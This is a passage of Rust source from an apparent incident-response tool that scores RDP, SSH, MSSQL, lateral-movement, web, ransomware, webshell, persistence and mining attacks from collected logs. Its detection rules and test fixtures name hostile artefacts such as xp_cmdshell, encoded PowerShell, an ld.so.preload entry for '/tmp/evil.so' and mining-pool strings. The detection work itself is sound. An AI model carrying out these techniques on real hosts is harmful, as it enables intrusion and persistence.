         CASE WHEN time=0 THEN COALESCE(summary,'') || ' [无事件时间；按批次锚点展示，不代表行为发生时刻]' ELSE summary END, rowid FROM linux_event
         WHERE COALESCE(NULLIF(time,0),?3) BETWEEN ?1 AND ?2 AND (
            source IN ('LinuxFilesinfo','CronJobsInfo','StartUpInfo','authorized_keysFileInfo',
                       'AccountAudit','RansomNote','CommandHistory','NetworkInfo','ListenPort',
                       'LnPersist','ProcessesInfo','ServiceFilesInfo','NetworkConnectionInfo','AuditLog','Syslog')
            OR content LIKE '%stratum%' OR content LIKE '%矿池%')
         ORDER BY time ASC,rowid ASC LIMIT 20001";
    if let Ok(mut stmt) = conn.prepare(row_sql) {
        let mut rows = stmt
            .query_map([t0, t1, snapshot_anchor], |r| {
                Ok((
                    r.get::<_, i64>(0)?, r.get::<_, String>(1)?, r.get::<_, Option<String>>(3)?,
                    r.get::<_, Option<String>>(4)?, r.get::<_, String>(5)?,
                    r.get::<_, String>(6)?, r.get::<_, Option<String>>(7)?, r.get::<_, i64>(8)?,
                ))
            })
            .map(|it| it.filter_map(Result::ok).collect::<Vec<_>>())
            .unwrap_or_default();
        if rows.len() > 20000 {
            rows.truncate(20000);
            trunc.push("linux");
        }
        for (time, source, ip, user, path, content, summary, id) in rows {
            let mk_ev = |time: i64, rule: &str, rule_title: &str, sev: &'static str, kc: &'static str,
                         actor: String, text: String, origin: String| Ev {
                time, module: "linux", batch: batch.into(), batch_name: batch_name.into(),
                severity: sev, rule: rule.into(), rule_title: rule_title.into(), kill_chain: kc,
                actor, text, origin, row_id: Some(id),
            };
            let text = if summary.as_deref().map(|s| !s.is_empty()).unwrap_or(false) {
                format!("{} {} {}", summary.unwrap_or_default(), content, path)
            } else {
                format!("{content} {path}")
            };
            let actor = ip.filter(|s| !s.is_empty()).or(user).unwrap_or_default();
            if source == "RansomNote" && s.ransom_notes.len() < 50 {
                let ev = mk_ev(time, "ransom-note", "勒索信文件", "严重", "impact", actor.clone(), text.clone(), source.clone());
                s.ransom_notes.push(ev.clone());
                push_ev(filtered, evidence, ev);
                continue;
            }
            for r in detect_rules::tag_linux(&source, &text) {
                if tags.len() < TAG_STREAM_CAP {
                    tags.push(TagHit { time, actor: actor.clone(), rule: r.id.to_string(), text: text.clone() });
                }
                let strong = r.severity >= detect_rules::Sev::High || !r.attack_type.is_empty();
                if !strong {
                    continue;
                }
                let ev = mk_ev(time, r.id, r.title, r.severity.label(), r.kill_chain, actor.clone(), text.clone(), source.clone());
                match r.attack_type {
                    "L2" if r.id == "l-webshell" && s.webshell_hits.len() < 50 => s.webshell_hits.push(ev.clone()),
                    "L3" if s.persist_hits.len() < 100 => s.persist_hits.push(ev.clone()),
                    "L4" if s.mining_hits.len() < 50 => s.mining_hits.push(ev.clone()),
                    _ => {}
                }
                push_ev(filtered, evidence, ev);
            }
        }
    }
}

// ---- 定性纯函数（必要证据 + 加分证据 → 高/中/低置信度）----

fn verdict(id: &str, name: &str, confidence: &str, bonus: usize, actors: Vec<serde_json::Value>, reasons: Vec<String>, first_seen: i64) -> serde_json::Value {
    json!({ "id": id, "name": name, "confidence": confidence, "score": bonus,
            "actors": actors, "reasons": reasons, "firstSeen": first_seen })
}

/// T1 RDP 利用攻击：必要=同 IP 先 4625 失败（≥3）后 4624 成功（类型 10/7）
fn classify_t1(s: &WinSignals) -> Option<serde_json::Value> {
    let mut actors = Vec::new();
    let mut reasons = Vec::new();
    let mut first = i64::MAX;
    let mut bonus = 0;
    for (ip, f) in &s.fail_by_ip {
        if f.count < 3 {
            continue;
        }
        let Some(&ok_t) = s.ok_rdp_by_ip.get(ip) else {
            continue;
        };
        if ok_t < f.first {
            continue; // 成功早于首次失败，非「先败后成」
        }
        let ext = is_external_ip(ip);
        if ext {
            bonus += 1;
        }
        if f.count >= 20 {
            bonus += 1;
        }
        if f.last - f.first > 600 {
            bonus += 1;
        }
        actors.push(json!({ "actor": ip, "external": ext, "failCount": f.count }));
        reasons.push(format!(
            "{ip} 在 {} 次登录失败后于 {} 成功登录（RDP 类型 10/7）",
            f.count,
            ok_time_text(ok_t)
        ));
        first = first.min(f.first);
    }
    if actors.is_empty() {
        return None;
    }
    if !s.terminal_rdp.is_empty() {
        bonus += 1;
    }
    let confidence = if bonus >= 2 { "高" } else if bonus == 1 { "中" } else { "低" };
    Some(verdict("T1", "RDP 利用攻击", confidence, bonus, actors, reasons, first))
}

/// T2 MSSQL 利用攻击：必要=MSSQL 失败登录（外网 IP ≥3）或高危语句 ⚠
fn classify_t2(s: &WinSignals) -> Option<serde_json::Value> {
    let mut actors = Vec::new();
    let mut reasons = Vec::new();
    let mut bonus = 0;
    let mut first = i64::MAX;
    for (ip, c) in &s.mssql_fail_by_ip {
        let ext = is_external_ip(ip);
        if *c >= 3 && ext {
            actors.push(json!({ "actor": ip, "external": ext, "failCount": c }));
            reasons.push(format!("{ip} MSSQL 失败登录 {c} 次（外网）"));
            bonus += 1;
            if *c >= 20 {
                bonus += 1;
            }
        }
    }
    if !s.mssql_danger.is_empty() {
        bonus += 1;
        reasons.push(format!("MSSQL 高危语句 ⚠ {} 条（xp_cmdshell/sp_oacreate/clr 等）", s.mssql_danger.len()));
        if let Some(t) = s.mssql_danger.first().map(|e| e.time) {
            first = first.min(t);
        }
    }
    if s.proc4688_susp.iter().any(|e| e.text.to_ascii_lowercase().contains("sqlps")) {
        bonus += 1;
        reasons.push("主机侧出现 sqlps.exe 执行痕迹".into());
    }
    if actors.is_empty() && s.mssql_danger.is_empty() {
        return None;
    }
    let confidence = if bonus >= 2 { "高" } else if bonus == 1 { "中" } else { "低" };
    Some(verdict("T2", "MSSQL 利用攻击", confidence, bonus, actors, reasons, first))
}

/// T3 PsExec/SMB 横向：必要=7045 横向特征（统一规则表 attack_type=T3）或 ADMIN$+类型3 登录共现或 smbexec 特征
fn classify_t3(s: &WinSignals) -> Option<serde_json::Value> {
    let mut actors = Vec::new();
    let mut reasons = Vec::new();
    let mut bonus = 0;
    let mut first = i64::MAX;
    // 7045 行走统一规则表（w-psexec-lateral / w-smbexec-lateral，attack_type=T3）
    for ev in &s.svc7045 {
        if detect_rules::tag_windows(Some(7045), &ev.text).iter().any(|r| r.attack_type == "T3" && r.kill_chain == "lateral-movement") {
            actors.push(json!({ "actor": ev.actor, "external": is_external_ip(&ev.actor) }));
            reasons.push(format!("新装服务呈横向工具特征：{}", truncate(&ev.text, 120)));
            first = first.min(ev.time);
        }
    }
    // ADMIN$ 共享访问 + 同 IP 类型 3 登录成功
    for (ip, t) in &s.ok_type3_by_ip {
        if s.admin_share_ips.contains(ip) {
            actors.push(json!({ "actor": ip, "external": is_external_ip(ip) }));
            reasons.push(format!("{ip} 网络登录成功（类型 3）且伴随 ADMIN$ 管理共享访问"));
            first = first.min(*t);
            bonus += 1;
        }
    }
    if s.svc7045.iter().filter(|ev| detect_rules::tag_windows(Some(7045), &ev.text).iter().any(|r| r.attack_type == "T3" && r.kill_chain == "lateral-movement")).count() > 1 {
        bonus += 1;
    }
    if s.proc4688_susp.iter().any(|e| e.text.to_ascii_lowercase().contains("psexec")) {
        bonus += 1;
        reasons.push("主机侧出现 psexec 执行痕迹".into());
    }
    if actors.is_empty() || reasons.is_empty() {
        return None;
    }
    let confidence = if bonus >= 2 { "高" } else if bonus == 1 { "中" } else { "低" };
    Some(verdict("T3", "PsExec/SMB 横向移动", confidence, bonus, actors, reasons, first))
}

/// T4 Web 入口攻击：必要=中间件攻击特征命中（规则表 attack_type=T4）+ 窗口内主机侧执行痕迹；
/// 同 IP 跨模块出现为强关联加分；Linux Webshell 共现为跨系统佐证（M3）
fn classify_t4(mw: &MwSignals, win: &WinSignals, lx: &LinuxSignals, db: &DbSignals) -> Option<serde_json::Value> {
    let mut reasons = Vec::new();
    let mut actors = Vec::new();
    let mut bonus = 0;
    let mut first = i64::MAX;
    if mw.attack_by_ip.is_empty() {
        return None;
    }
    for (ip, c) in &mw.attack_by_ip {
        let ext = is_external_ip(ip);
        actors.push(json!({ "actor": ip, "external": ext, "mwHits": c }));
        if win.host_exec_ips.contains(ip) {
            bonus += 2;
            reasons.push(format!("{ip} 同时出现在中间件攻击流量与主机侧执行事件（强关联）"));
        }
        // D2 跨源强关联：同主体在数据库日志出现注入/后门/爆破等攻击语句（Web 入口 → 库内落地的下一跳证据）
        if let Some(dc) = db.attack_by_ip.get(ip) {
            bonus += 2;
            reasons.push(format!("{ip} 同时出现在中间件攻击流量与数据库攻击语句（跨源强关联，中间件 {c} 条 / 数据库 {dc} 条命中）"));
        }
    }
    reasons.push(format!("中间件窗口内攻击特征命中 {} 个来源 IP（注入/穿越/Webshell 路径/上传等）", mw.attack_by_ip.len()));
    for (title, c) in mw.rule_hits.iter().take(3) {
        reasons.push(format!("「{title}」命中 {c} 次"));
    }
    // D2：数据库侧注入语句（general.log/PG statement 原文）——独立加分项
    if !db.sqli_hits.is_empty() {
        bonus += 1;
        reasons.push(format!("数据库侧注入语句 {} 条（如 {}）", db.sqli_hits.len(),
            db.sqli_hits.first().map(|e| truncate(&e.text, 100)).unwrap_or_default()));
        first = first.min(db.sqli_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX));
    }
    if !mw.webshell_hits.is_empty() {
        bonus += 1;
        reasons.push(format!("Webshell 路径命中 {} 次（如 {}）", mw.webshell_hits.len(),
            mw.webshell_hits.first().map(|e| truncate(&e.text, 100)).unwrap_or_default()));
        first = first.min(mw.webshell_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX));
    }
    if mw.upload_hits > 0 {
        bonus += 1;
        reasons.push(format!("敏感文件上传行为 {} 次", mw.upload_hits));
    }
    // 利用成功：攻击特征行返回 2xx（如 cmd=id 探测 200），区别于纯探测被 4xx 拒绝；
    // 严重/高危级规则（RCE/Webshell/注入）成功 → 强加分（后渗透迹象），中低危 → 弱加分
    if mw.success_hits > 0 {
        let boost = if mw.success_critical { 3 } else { 1 };
        bonus += boost;
        reasons.push(format!(
            "攻击特征请求返回 2xx（利用可能成功）{} 次{}",
            mw.success_hits,
            mw.success_examples.first().map(|e| format!("，如 {e}")).unwrap_or_default()
        ));
        first = first.min(mw.success_first);
    }
    if !lx.webshell_hits.is_empty() {
        bonus += 1;
        reasons.push(format!("Linux 侧 Webshell 检出 {} 处（跨系统同型入口佐证）", lx.webshell_hits.len()));
        first = first.min(lx.webshell_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX));
    }
    // 必要：主机侧在窗口内有执行痕迹（有 windows/linux 批次时）；无主机数据时降级低置信
    if !win.proc4688_susp.is_empty() || !win.svc7045.is_empty() || !lx.webshell_hits.is_empty() {
        bonus += 1;
    } else {
        reasons.push("窗口内未见主机侧执行事件（无 Windows/Linux 批次或时间不重叠），仅中间件侧证据".into());
    }
    let confidence = if bonus >= 3 { "高" } else if bonus >= 2 { "中" } else { "低" };
    Some(verdict("T4", "Web 入口攻击", confidence, bonus, actors, reasons, first))
}

/// T5 勒索专项：必要=勒索信（双端工件/事件）或勒索家族规则命中；勒索信为强锚点；
/// Q6：plaso 时间线勒索落地痕迹（f-ransom-file）补主机侧证据（T5 定性常缺的一环）
fn classify_t5(win: &WinSignals, lx: &LinuxSignals, fs: &FsSignals) -> Option<serde_json::Value> {
    let mut reasons = Vec::new();
    let mut bonus = 0;
    let mut first = i64::MAX;
    let notes = win.ransom_note_count + lx.ransom_notes.len() as u64;
    if notes == 0 && win.ransom_rule_hits.is_empty() && fs.ransom_hits.is_empty() {
        return None;
    }
    if notes > 0 {
        bonus += 2;
        reasons.push(format!("勒索信 {notes} 封（mtime 即加密时刻锚点，家族推断见信内容）"));
        if let Some(t) = lx.ransom_notes.first().map(|e| e.time) {
            first = first.min(t);
        }
    }
    if !win.ransom_rule_hits.is_empty() {
        bonus += 1;
        reasons.push(format!("勒索家族/前兆特征命中 {} 条（母体名/删除卷影等）", win.ransom_rule_hits.len()));
        if let Some(t) = win.ransom_rule_hits.first().map(|e| e.time) {
            first = first.min(t);
        }
    }
    if !fs.ransom_hits.is_empty() {
        bonus += 1;
        reasons.push(format!("主机取证时间线勒索落地痕迹 {} 条（如 {}）", fs.ransom_hits.len(),
            fs.ransom_hits.first().map(|e| truncate(&e.text, 100)).unwrap_or_default()));
        first = first.min(fs.ransom_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX));
    }
    let actors = lx
        .ransom_notes
        .iter()
        .chain(win.ransom_rule_hits.iter())
        .chain(fs.ransom_hits.iter())
        .filter(|e| !e.actor.is_empty())
        .map(|e| json!({ "actor": e.actor, "external": is_external_ip(&e.actor) }))
        .collect::<Vec<_>>();
    let confidence = if bonus >= 2 { "高" } else { "中" };
    Some(verdict("T5", "勒索软件专项", confidence, bonus, actors, reasons, first))
}

/// T6 银狐专项：必要=可疑下载（可执行附件）且伴随远控/命令执行（下载→执行→远控链条）
fn classify_t6(win: &WinSignals) -> Option<serde_json::Value> {
    if win.download_susp.is_empty() {
        return None;
    }
    let mut reasons = Vec::new();
    let mut bonus = 0;
    let mut first = i64::MAX;
    let chain = !win.rat_hits.is_empty() || !win.proc4688_susp.is_empty();
    if !chain {
        return None;
    }
    reasons.push(format!("可疑下载（可执行/脚本附件）{} 次，如 {}", win.download_susp.len(),
        win.download_susp.first().map(|e| truncate(&e.text, 100)).unwrap_or_default()));
    first = first.min(win.download_susp.iter().map(|e| e.time).min().unwrap_or(i64::MAX));
    if !win.rat_hits.is_empty() {
        bonus += 2;
        reasons.push(format!("远控服务命中 {} 次（下载→远控链条完整）", win.rat_hits.len()));
        first = first.min(win.rat_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX));
    }
    if !win.proc4688_susp.is_empty() {
        bonus += 1;
        reasons.push(format!("下载后伴随主机侧命令执行 {} 次", win.proc4688_susp.len()));
    }
    let actors = win
        .download_susp
        .iter()
        .filter(|e| !e.actor.is_empty())
        .map(|e| json!({ "actor": e.actor, "external": is_external_ip(&e.actor) }))
        .collect::<Vec<_>>();
    let confidence = if bonus >= 3 { "高" } else if bonus == 2 { "中" } else { "低" };
    Some(verdict("T6", "银狐专项（钓鱼投递→远控）", confidence, bonus, actors, reasons, first))
}

/// L1 SSH 爆破入侵：必要=同 IP 先失败（≥3）后成功；加分=外网/root 直接登录/失败规模与跨度
fn classify_l1(s: &LinuxSignals) -> Option<serde_json::Value> {
    let mut actors = Vec::new();
    let mut reasons = Vec::new();
    let mut bonus = 0;
    let mut first = i64::MAX;
    for (ip, f) in &s.ssh_fail_by_ip {
        if f.count < 3 {
            continue;
        }
        let Some(&ok_t) = s.ssh_ok_by_ip.get(ip) else {
            continue;
        };
        if ok_t < f.first {
            continue;
        }
        let ext = is_external_ip(ip);
        if ext {
            bonus += 1;
        }
        if f.count >= 20 {
            bonus += 1;
        }
        if f.last - f.first > 600 {
            bonus += 1;
        }
        if s.root_login_ips.contains(ip) {
            bonus += 1;
            reasons.push(format!("{ip} 爆破成功后以 root 直接登录"));
        }
        actors.push(json!({ "actor": ip, "external": ext, "failCount": f.count }));
        reasons.push(format!(
            "{ip} SSH 失败 {} 次后成功登录（{}）",
            f.count,
            ok_time_text(ok_t)
        ));
        first = first.min(f.first);
    }
    if actors.is_empty() {
        return None;
    }
    let confidence = if bonus >= 2 { "高" } else if bonus == 1 { "中" } else { "低" };
    Some(verdict("L1", "SSH 爆破入侵", confidence, bonus, actors, reasons, first))
}

/// L2 Webshell 入侵：必要=Webshell 检出
/// EVD-01：单条命中为「采集器初筛信号」降中置信，≥2 处独立检出才给高
fn classify_l2(s: &LinuxSignals) -> Option<serde_json::Value> {
    if s.webshell_hits.is_empty() {
        return None;
    }
    let actors = s
        .webshell_hits
        .iter()
        .filter(|e| !e.actor.is_empty())
        .map(|e| json!({ "actor": e.actor, "external": is_external_ip(&e.actor) }))
        .collect::<Vec<_>>();
    let n = s.webshell_hits.len();
    let mut reasons = vec![format!("Webshell 检出 {n} 处（如 {}）",
        s.webshell_hits.first().map(|e| truncate(&e.text, 100)).unwrap_or_default())];
    if n < 2 {
        reasons.push("单条命中为采集器初筛信号，建议核对该文件内容与 mtime".into());
    }
    let first = s.webshell_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX);
    let confidence = if n >= 2 { "高" } else { "中" };
    Some(verdict("L2", "Webshell 入侵", confidence, if n >= 2 { 3 } else { 1 }, actors, reasons, first))
}

/// L3 持久化后门：必要=公钥后门/可疑 cron/systemd/账户变更命中
fn classify_l3(s: &LinuxSignals) -> Option<serde_json::Value> {
    if s.persist_hits.is_empty() {
        return None;
    }
    let actors = s
        .persist_hits
        .iter()
        .filter(|e| !e.actor.is_empty())
        .map(|e| json!({ "actor": e.actor, "external": is_external_ip(&e.actor) }))
        .collect::<Vec<_>>();
    let reasons = vec![format!("持久化痕迹 {} 条（公钥后门/可疑计划任务/systemd 单元/账户变更）", s.persist_hits.len())];
    let first = s.persist_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX);
    let confidence = if s.persist_hits.len() >= 2 { "高" } else { "中" };
    Some(verdict("L3", "持久化后门", confidence, s.persist_hits.len().min(4), actors, reasons, first))
}

/// L4 挖矿/恶意外联：必要=矿池/挖矿特征命中；多条命中或单条强特征为高置信
fn classify_l4(s: &LinuxSignals) -> Option<serde_json::Value> {
    if s.mining_hits.is_empty() {
        return None;
    }
    let actors = s
        .mining_hits
        .iter()
        .filter(|e| !e.actor.is_empty())
        .map(|e| json!({ "actor": e.actor, "external": is_external_ip(&e.actor) }))
        .collect::<Vec<_>>();
    let reasons = vec![format!("矿池/挖矿外联特征命中 {} 条（如 {}）", s.mining_hits.len(),
        s.mining_hits.first().map(|e| truncate(&e.text, 100)).unwrap_or_default())];
    let first = s.mining_hits.iter().map(|e| e.time).min().unwrap_or(i64::MAX);
    let confidence = if s.mining_hits.len() >= 2 { "高" } else { "中" };
    Some(verdict("L4", "挖矿/恶意外联", confidence, s.mining_hits.len().min(4), actors, reasons, first))
}

fn truncate(s: &str, n: usize) -> String {
    if s.chars().count() <= n {
        s.to_string()
    } else {
        s.chars().take(n).collect::<String>() + "…"
    }
}

/// 智能攻击时间定位：按小时聚合异常事件密度，给出候选锚点（Top 5）。
/// module/batch_id 过滤与 analyze 同口径：选定批次时仅统计该批次（跨模块目录按 ID 过滤，不属于的模块自然为空）。
pub fn smart_locate(module: Option<String>, batch_id: Option<String>) -> Result<serde_json::Value> {
    smart_locate_inner(module, batch_id, None)
}

pub(crate) fn smart_locate_from(module: &str, input: &TraceBatch<'_>) -> Result<serde_json::Value> {
    smart_locate_inner(Some(module.to_owned()), Some(input.id.to_owned()), Some(std::slice::from_ref(input)))
}

fn smart_locate_inner(module: Option<String>, batch_id: Option<String>, input: Option<&[TraceBatch<'_>]>) -> Result<serde_json::Value> {
    let mut buckets: BTreeMap<i64, (u64, Vec<String>)> = BTreeMap::new();
    let want_windows = module.as_deref().map(|m| m == "windows").unwrap_or(true);
    let want_mw = module.as_deref().map(|m| m == "middleware").unwrap_or(true);
    let want_linux = module.as_deref().map(|m| m == "linux").unwrap_or(true);
    let want_db = module.as_deref().map(|m| m == "database").unwrap_or(true);
    if want_windows {
        for (id, name, dir) in batches("windows", &batch_id, input) {
            let Ok(conn) = scan_connection(input, "windows", &id, || Ok(crate::services::windows::db::open_readonly(&dir)?)) else {
                continue;
            };
            let Ok(mut stmt) = conn.prepare(
                "SELECT (time/3600)*3600 AS h, COUNT(*) FROM windows_event
                 WHERE event_id IN (4625,7045,1102) OR summary LIKE '%⚠%' GROUP BY h",
            ) else {
                continue;
            };
            let pairs: Vec<(i64, u64)> = stmt
                .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (h, c) in pairs {
                let e = buckets.entry(h).or_insert((0, Vec::new()));
                e.0 += c;
                e.1.push(format!("windows:{name}"));
            }
        }
    }
    if want_mw {
        for (id, name, dir) in batches("web", &batch_id, input) {
            let Ok(conn) = scan_connection(input, "web", &id, || Ok(crate::services::middleware::db::open_readonly(&dir)?)) else {
                continue;
            };
            let Ok(mut stmt) = conn.prepare(
                "SELECT (时间/3600)*3600 AS h, COUNT(*) FROM MiddlewareAccessLog WHERE 状态码 >= 400 GROUP BY h",
            ) else {
                continue;
            };
            let pairs: Vec<(i64, u64)> = stmt
                .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (h, c) in pairs {
                let e = buckets.entry(h).or_insert((0, Vec::new()));
                e.0 += c;
                e.1.push(format!("middleware:{name}"));
            }
        }
    }
    if want_linux {
        for (id, name, dir) in batches("linux", &batch_id, input) {
            let Ok(conn) = scan_connection(input, "linux", &id, || Ok(crate::services::linux::db::open_readonly(&dir)?)) else {
                continue;
            };
            // 异常口径对齐 gather_linux：SSH 登录失败 + 高价值来源 ⚠ 汇总行
            let Ok(mut stmt) = conn.prepare(
                "SELECT (time/3600)*3600 AS h, COUNT(*) FROM linux_event
                 WHERE (source='UserLoginInfo' AND (content LIKE '%Failed%' OR content LIKE '%失败%'))
                    OR summary LIKE '%⚠%' GROUP BY h",
            ) else {
                continue;
            };
            let pairs: Vec<(i64, u64)> = stmt
                .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (h, c) in pairs {
                let e = buckets.entry(h).or_insert((0, Vec::new()));
                e.0 += c;
                e.1.push(format!("linux:{name}"));
            }
        }
    }
    if want_db {
        for (id, name, dir) in batches("db", &batch_id, input) {
            let Ok(conn) = scan_connection(input, "db", &id, || Ok(crate::services::database::db::open_readonly(&dir)?)) else {
                continue;
            };
            // D2：数据库侧异常密度（认证失败/错误行/listener 失败）
            let Ok(mut stmt) = conn.prepare(
                "SELECT (time/3600)*3600 AS h, COUNT(*) FROM database_event
                 WHERE kind IN ('auth_failed','error','warn','listener_error') AND time > 0 GROUP BY h",
            ) else {
                continue;
            };
            let pairs: Vec<(i64, u64)> = stmt
                .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (h, c) in pairs {
                let e = buckets.entry(h).or_insert((0, Vec::new()));
                e.0 += c;
                e.1.push(format!("database:{name}"));
            }
        }
    }
    // E6：EDR 侧异常密度——用户可写目录进程的外网外联按小时聚合（c_time 毫秒）；
    // 模块过滤与各模块同口径（module=edr 或 None 才参与，防 windows 定位被 edr 桶污染）
    let want_edr = module.as_deref().map(|m| m == "edr").unwrap_or(true);
    if want_edr {
        for (id, name, dir) in batches("edr", &batch_id, input) {
            let Ok(conn) = scan_connection(input, "edr", &id, || crate::services::edr::query::open_readonly(&dir)) else {
                continue;
            };
        let Ok(mut stmt) = conn.prepare(
            "SELECT (CAST(n.c_time AS INTEGER)/3600000)*3600 AS h, COUNT(*)
             FROM net_connect_operator n
             LEFT JOIN processes p ON p.hash = n.src_hash
             LEFT JOIN files f ON f.hash = p.p_path_hash
             WHERE CAST(n.c_time AS INTEGER) > 0
               AND (IFNULL(f.file,'') LIKE '%appdata%' OR IFNULL(f.file,'') LIKE '%\\temp\\%'
                    OR IFNULL(f.file,'') LIKE '%users\\public%' OR IFNULL(f.file,'') LIKE '%programdata%')
             GROUP BY h",
        ) else {
            continue;
        };
        let pairs: Vec<(i64, u64)> = stmt
            .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for (h, c) in pairs {
            let e = buckets.entry(h).or_insert((0, Vec::new()));
            e.0 += c;
            e.1.push(format!("edr:{name}"));
        }
        }
    }
    // P0-4：剔除脏时间桶——time<=0（无时间戳事件的 1970 桶）与明显越界值（<2015 或未来）。
    // 这些桶会抢锚点（实测：Linux 批次 ts=0 count=20 排第一、Windows 快照 1900 脏值），
    // 误导智能定位把分析起点指向 1970/1900。
    const MIN_TS: i64 = 1_420_070_400; // 2015-01-01
    const MAX_TS: i64 = 4_102_444_800; // 2100-01-01
    let mut cands: Vec<(i64, u64, Vec<String>)> = buckets
        .into_iter()
        .filter(|(h, _)| *h >= MIN_TS && *h < MAX_TS)
        .map(|(h, (c, m))| (h, c, m))
        .collect();
    cands.sort_by(|a, b| b.1.cmp(&a.1));
    Ok(json!({
        "candidates": cands.into_iter().take(5).map(|(ts, c, modules)| json!({
            "ts": ts, "count": c, "modules": modules,
            "label": chrono::DateTime::from_timestamp(ts, 0)
                .map(|d| d.format("%Y-%m-%d %H:00").to_string()).unwrap_or_default(),
        })).collect::<Vec<_>>(),
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ordinary_services_do_not_increase_lateral_confidence() {
        let ev = |text: &str| Ev { time: 100, module: "windows", batch: "test".into(), batch_name: "test".into(), severity: "", rule: "".into(), rule_title: "".into(), kill_chain: "", actor: "LocalSystem".into(), text: text.into(), origin: "".into(), row_id: None };
        let mut s = WinSignals::default();
        s.svc7045.push(ev("服务 PSEXESVC 映像 C:\\Windows\\PSEXESVC.exe"));
        let baseline = classify_t3(&s).unwrap();
        s.svc7045.push(ev("Lenovo driver helper C:\\Program Files\\Lenovo\\driver.exe"));
        s.svc7045.push(ev("Logitech Update C:\\Program Files\\Logitech\\update.exe"));
        assert_eq!(classify_t3(&s).unwrap()["confidence"], baseline["confidence"]);
        s.svc7045.remove(0);
        assert!(classify_t3(&s).is_none(),"只有普通服务安装不能定性为横向移动");
    }

    /// TLSC-02：「先败后成」理由里的成功登录时刻无有效时间时，不得渲染成 01-01 00:00:00
    #[test]
    fn undated_success_login_time_is_rendered_as_unknown() {
        for ts in [0, -1] {
            assert_eq!(ok_time_text(ts), crate::services::UNKNOWN_TIME_TEXT);
        }
        assert_eq!(ok_time_text(1_795_549_290), "11-24 19:41:30");
    }

    #[test]
    fn t4_joins_real_ip_by_logon_session_not_username() {
        let dir = std::env::temp_dir().join(format!("tl-logon-ip-{}",uuid::Uuid::new_v4()));
        let _guard_dir = crate::testutil::TempRoot::adopt(dir.clone());
        std::fs::create_dir_all(&dir).unwrap();
        let conn=crate::services::windows::db::create_for_import(&dir).unwrap();
        conn.execute_batch(r#"INSERT INTO windows_event(source_file,time,event_id,ip,user,data_json,summary,provider,login_type) VALUES
         ('Security.evtx',1000,4624,'192.0.2.44','admin','{"TargetLogonId":"0x123"}','login','Security',3),
         ('Security.evtx',1010,4688,NULL,'admin','{"SubjectLogonId":"0x123"}','powershell -enc payload','Security',NULL);"#).unwrap();
        let (mut signals,mut evidence,mut tags,mut filtered,mut trunc)=(WinSignals::default(),vec![],vec![],0,vec![]);
        gather_windows(&conn,"test","test",900,1100,1000,&mut signals,&mut evidence,&mut tags,&mut filtered,&mut trunc);
        assert!(signals.host_exec_ips.contains("192.0.2.44"));
        assert!(!signals.host_exec_ips.contains("admin"));
        drop(conn);std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn windows_undated_wmi_and_hidden_acct_visible_at_snapshot_anchor() {
        let dir = std::env::temp_dir().join(format!("tl-win-anchor-{}", uuid::Uuid::new_v4()));
        let _guard_dir = crate::testutil::TempRoot::adopt(dir.clone());
        std::fs::create_dir_all(&dir).unwrap();
        let conn = crate::services::windows::db::create_for_import(&dir).unwrap();
        conn.execute_batch(r#"INSERT INTO windows_event(source_file,time,event_id,ip,user,data_json,summary,provider) VALUES
         ('tlsc:sys_autorun',0,0,NULL,NULL,'{}','⚠ WMI 订阅 __CommandLineEventConsumer：Name=upd','Autorun'),
         ('tlsc:win_user_check',0,0,NULL,NULL,'{}','⚠ 隐藏账户痕迹：SID S-1-5-21-x','UserCheck');"#).unwrap();
        let (mut signals, mut evidence, mut tags, mut filtered, mut trunc) = (WinSignals::default(), vec![], vec![], 0, vec![]);
        gather_windows(&conn, "test", "test", 900, 1100, 1000, &mut signals, &mut evidence, &mut tags, &mut filtered, &mut trunc);
        assert!(evidence.iter().any(|e| e.rule == "w-wmi-subscription" && e.time == 1000 && e.text.contains("不代表行为发生时刻")));
        assert!(evidence.iter().any(|e| e.rule == "w-hidden-acct" && e.time == 1000 && e.text.contains("不代表行为发生时刻")));
        evidence.clear();
        gather_windows(&conn, "test", "test", 1900, 2100, 1000, &mut signals, &mut evidence, &mut tags, &mut filtered, &mut trunc);
        assert!(evidence.is_empty(), "窗口外不得误捞快照锚定行");
    }

    #[test]
    fn linux_undated_persistence_is_visible_at_snapshot_anchor() {
        let conn = WinConn::open_in_memory().unwrap();
        conn.execute_batch("CREATE TABLE linux_event(time INTEGER,source TEXT,kind TEXT,ip TEXT,user TEXT,path TEXT,content TEXT,summary TEXT);
          INSERT INTO linux_event VALUES(0,'LnPersist','preload',NULL,'root','/etc/ld.so.preload','/tmp/evil.so','ld.so.preload /tmp/evil.so');").unwrap();
        let (mut signals,mut evidence,mut tags,mut filtered,mut trunc)=(LinuxSignals::default(),vec![],vec![],0,vec![]);
        gather_linux(&conn,"test","test",900,1100,1000,&mut signals,&mut evidence,&mut tags,&mut filtered,&mut trunc);
        assert!(!evidence.is_empty(), "LnPersist 必须进引擎，不能采而不用");
        assert!(evidence.iter().all(|e|e.time==1000 && e.text.contains("不代表行为发生时刻")));
        evidence.clear();
        gather_linux(&conn,"test","test",1900,2100,1000,&mut signals,&mut evidence,&mut tags,&mut filtered,&mut trunc);
        assert!(evidence.is_empty(),"不能把快照锚定到任意查询窗口");
    }

    #[test]
    fn external_ip_check() {
        assert!(is_external_ip("152.237.230.31"));
        assert!(!is_external_ip("10.1.1.5"));
        assert!(!is_external_ip("192.168.5.230"));
        assert!(!is_external_ip("172.16.0.1"));
        assert!(!is_external_ip("127.0.0.1"));
        assert!(!is_external_ip(""));
    }

    #[test]
    fn t1_requires_fail_then_success() {
